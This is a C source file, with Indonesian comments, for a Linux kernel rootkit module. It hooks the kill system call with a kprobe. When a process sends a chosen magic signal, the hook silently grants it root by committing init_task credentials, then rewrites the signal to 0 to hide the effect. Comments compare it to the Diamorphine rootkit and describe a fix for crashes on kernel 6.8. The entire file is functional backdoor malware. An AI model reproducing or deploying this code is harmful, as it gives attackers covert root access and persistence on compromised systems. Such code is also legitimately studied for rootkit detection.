/*
 * hook_kill.c — LPE via sinyal magic (kprobe pada __x64_sys_kill).
 *
 * Konsep (gaya bds "kill000" / Diamorphine "kill -64"):
 *   user menjalankan:  kill -s 63 1
 *   hook menangkap SEBELUM syscall dieksekusi:
 *     - grant root ke proses PEMANGGIL (current), BUKAN pid tujuan
 *     - ubah argumen jadi kill(pid, 0) -> ceksaja, tidak berbahaya
 *   -> pemanggil keluar dari syscall dengan uid=0, tanpa efek samping.
 *
 * x86_64:
 *   __x64_sys_kill(const struct pt_regs *regs) -> arg1 ada di regs->di
 *   di dalam pt_regs syscall itu: di = pid, si = sig
 */
#include <linux/kprobes.h>
#include <linux/cred.h>
#include <linux/sched.h>
#include "rkit.h"

/* tipe fungsi kernel yang dicari via resolver (tidak dipanggil langsung,
 * jadi tidak tergantung ekspor) */
typedef struct cred *(*rk_pkc_t)(struct task_struct *);
typedef int         (*rk_cc_t)(struct cred *);

static rk_pkc_t f_prepare_kernel_cred;
static rk_cc_t  f_commit_creds;
static struct task_struct *f_init_task;   /* &init_task via resolver */

static int kill_pre(struct kprobe *kp, struct pt_regs *regs)
{
	struct pt_regs *sregs;

	(void)kp;
	sregs = (struct pt_regs *)regs->di;     /* arg1: pt_regs* syscall */
	if (!sregs)
		return 0;

	if (sregs->si == RK_LPE_SIG) {
		if (!f_commit_creds || !f_prepare_kernel_cred || !f_init_task) {
			f_prepare_kernel_cred =
				(rk_pkc_t)rk_lookup("prepare_kernel_cred");
			f_commit_creds =
				(rk_cc_t)rk_lookup("commit_creds");
			f_init_task =
				(struct task_struct *)rk_lookup("init_task");
		}
		if (f_commit_creds && f_prepare_kernel_cred && f_init_task) {
			/*
			 * CATATAN kernel6.8 (bukti: Server-June-7-2026,
			 * 6.8.0-151,2026-11-29): prepare_kernel_cred(NULL)
			 * MEMICU OOPS:
			 *   BUG: kernel NULL pointer dereference, address:0
			 *   RIP: prepare_kernel_cred+0x1d7 (Comm: sh)
			 * -> jalur argumen NULL tidak lagi aman di kernel baru.
			 * Perbaikan: berikan &init_task (symbol via resolver) —
			 * task valid yang selalu ada; kompatibel dari era lama
			 * s/d6.8. Guard hasil NULL: jangan commit_creds(NULL).
			 */
			struct cred *nc = f_prepare_kernel_cred(f_init_task);

			if (nc) {
				f_commit_creds(nc);
				/* ubah jadi kill(pid, 0): ceksaja, selamat */
				sregs->si = 0;
				pr_info("rkit: root diberikan ke pid %d\n",
					(int)current->pid);
			} else {
				pr_warn("rkit: prepare_kernel_cred gagal"
					" (hasil NULL) — LPE dibatalkan\n");
			}
		} else {
			pr_warn("rkit: symbol prepare_kernel_cred/"
				"commit_creds/init_task tak ditemukan\n");
		}
	}
	return 0;                              /*0 = lanjut ke fungsi asli */
}

static struct kprobe kp_kill = {
	.pre_handler = kill_pre,
	.symbol_name = "__x64_sys_kill",
};

int rk_kill_init(void)
{
	int ret = register_kprobe(&kp_kill);

	if (ret)
		pr_err("rkit: kill kprobe gagal (%d)\n", ret);
	else
		pr_info("rkit: hook kill aktif (sinyal %d = give root)\n",
			RK_LPE_SIG);
	return ret;
}

void rk_kill_exit(void)
{
	unregister_kprobe(&kp_kill);
	f_commit_creds = NULL;
	f_prepare_kernel_cred = NULL;
	f_init_task = NULL;
}
